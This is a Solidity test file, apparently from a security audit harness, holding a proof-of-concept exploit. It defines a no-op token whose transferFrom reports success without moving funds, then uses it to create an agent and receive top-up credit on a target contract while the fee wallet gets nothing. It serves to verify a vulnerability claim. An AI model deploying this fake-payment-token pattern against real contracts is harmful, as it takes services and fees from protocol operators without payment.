// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

// Realistic variant of the claim: a token whose transferFrom returns true but performs no transfer.
// (The claimed "returns false" variant is caught by SafeERC20 and reverts, so it cannot be reached.)
contract NoopToken_9015_L03b1_r4 {
    mapping(address => uint256) private _balances;
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address a) external view returns (uint256) { return _balances[a]; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract Exploit_9015_L03b1_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        NoopToken_9015_L03b1_r4 badToken = new NoopToken_9015_L03b1_r4();
        blueprint.addPaymentAddress(address(badToken));
        blueprint.setCreateAgentTokenCost(address(badToken), 100e18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
        _measureToken(address(badToken));

        uint256 feeBefore = badToken.balanceOf(feeWallet);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            address(badToken)
        );

        uint256 feeAfter = badToken.balanceOf(feeWallet);

        // Harmful outcome: agent created while fee wallet received nothing.
        assertTrue(requestID != bytes32(0), "agent not created");
        assertEq(feeAfter - feeBefore, 0, "fee was collected, vulnerability not present");

        // Record the unpaid fee as the claimed harm.
        _impact("unpaid_fee", 100e18);
        // Owner must have added the malicious payment token.
        _impact("cond_admin_action", 1);

        // Also demonstrate userTopUp crediting without any token transfer.
        vm.prank(attacker);
        blueprint.userTopUp(address(badToken), 100e18);
        assertEq(blueprint.userTopUpMp(attacker, address(badToken)), 100e18, "topup not credited");
        assertEq(badToken.balanceOf(feeWallet), feeBefore, "topup transferred tokens");
    }
}


